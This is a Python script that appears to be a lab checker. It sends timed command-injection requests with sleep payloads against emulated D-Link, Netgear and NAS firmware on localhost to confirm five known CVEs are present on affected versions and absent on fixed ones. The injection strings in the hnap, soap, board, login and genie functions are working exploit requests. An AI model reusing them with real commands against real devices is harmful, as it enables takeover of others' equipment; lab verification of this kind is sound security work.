#!/usr/bin/env python3
"""Checks that each emulated device answers, and that its known exploited
vulnerability is there on the affected firmware and not on the fixed one:
a command injection asked to sleep, for two lengths of time, and nothing
else. yawast has no checks for these yet; this is what the lab is for."""
import concurrent.futures, http.client, sys, time, urllib.parse

HNAP = "http://purenetworks.com/HNAP1/GetDeviceSettings"
SOAP = ('<?xml version="1.0"?><s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/"><s:Body>'
        '<u:GetStatusInfo xmlns:u="urn:schemas-upnp-org:service:WANIPConnection:1"/></s:Body></s:Envelope>')
FORM = {"Content-Type": "application/x-www-form-urlencoded"}


def form(**fields):
    return urllib.parse.urlencode(fields)


def hnap(s):  # CVE-2015-2051: the SOAPAction header
    cmd = f"/`sleep {s}`" if s else ""
    return "POST", "/HNAP1/", "x", {"Content-Type": "text/xml", "SOAPAction": f'"{HNAP}{cmd}"'}


def soap(s):  # CVE-2018-6530: soap.cgi's service, not URL-decoded
    cmd = f";sleep${{IFS}}{s};" if s else ""
    return "POST", f"/soap.cgi?service=WANIPConn1{cmd}", SOAP, {
        "Content-Type": "text/xml", "SOAPAction": '"urn:schemas-upnp-org:service:WANIPConnection:1#GetStatusInfo"'}


def board(s):  # CVE-2016-1555: boardDataWW.php's macAddress
    cmd = f";sleep {s} #" if s else ""
    return "POST", "/boardDataWW.php", form(macAddress="112233445566" + cmd, reginfo="0", writeData="Submit"), FORM


def login(s):  # CVE-2019-16057: login_mgr.cgi's port
    cmd = f"`sleep {s}`" if s else ""
    return "POST", "/cgi-bin/login_mgr.cgi", form(C1="ON", cmd="login", f_type="1", f_username="admin", pre_pwd="1", pwd="1", ssl="1", ssl_port="1", webpage="", port="80" + cmd), FORM


def genie(s):  # CVE-2016-6277: the path after cgi-bin/
    cmd = f"sleep${{IFS}}{s}" if s else "x"
    return "GET", f"/cgi-bin/;{cmd}", None, {}


# name, port, a port to wait for, probe, vulnerable
DEVICES = [
    ("DIR-645 1.04B12 (CVE-2015-2051)", 11050, 11050, hnap, True),
    ("DIR-645 1.05B01 (fixed)", 11051, 11051, hnap, False),
    ("DIR-868L 1.12B04 (CVE-2018-6530)", 11053, 11052, soap, True),
    ("WNAP320 2.0.3 (CVE-2016-1555)", 11054, 11054, board, True),
    ("WNAP320 3.0.5.0 (fixed)", 11055, 11055, board, False),
    ("DNS-320 2.05B08 (CVE-2019-16057)", 11056, 11056, login, True),
    ("R7000 1.0.7.2 (CVE-2016-6277)", 11057, 11057, genie, True),
]


def ask(port, method, path, body, headers):
    start = time.time()
    c = http.client.HTTPConnection("127.0.0.1", port, timeout=20)
    c.putrequest(method, path, skip_accept_encoding=True)
    data = (body or "").encode()
    for k, v in headers.items():
        c.putheader(k, v)
    if body is not None:
        c.putheader("Content-Length", str(len(data)))
    c.endheaders(data or None)
    try:
        r = c.getresponse()
    except http.client.BadStatusLine:  # the command's own output, with no status (R7000)
        return 0, time.time() - start
    try:
        r.read()
    except http.client.IncompleteRead:  # the DIR-645 ends some answers short
        pass
    return r.status, time.time() - start


def ready(port):
    """Up, and still up: a NAS restarts its web server as it boots."""
    good, end = 0, time.time() + 120
    while time.time() < end:
        try:
            good = good + 1 if ask(port, "GET", "/", None, {})[0] else 0
        except (OSError, http.client.HTTPException):
            good = 0
        if good == 4:
            return True
        time.sleep(2)
    return False


def check(device):
    name, port, web, probe, want = device
    if not ready(web):
        return f"{name}: no answer", False
    took = []
    for s in (0, 2, 5):
        try:
            took.append(ask(port, *probe(s)))
        except (OSError, http.client.HTTPException) as e:
            return f"{name}: {e!r}", False
    got = took[0][1] < 1.5 and 2 <= took[1][1] < 4 and 5 <= took[2][1] < 7
    line = ", ".join(f"{t:.2f}s ({status})" for status, t in took)
    return f"{name}: {'runs the command' if got else 'does not'}: {line}", got == want


only = sys.argv[1:]
chosen = [d for d in DEVICES if not only or any(o.lower() in d[0].lower() for o in only)]
bad = 0
with concurrent.futures.ThreadPoolExecutor() as pool:
    for line, ok in pool.map(check, chosen):
        bad += not ok
        print(line + ("" if ok else "   <-- UNEXPECTED"))
raise SystemExit(1 if bad or not chosen else 0)
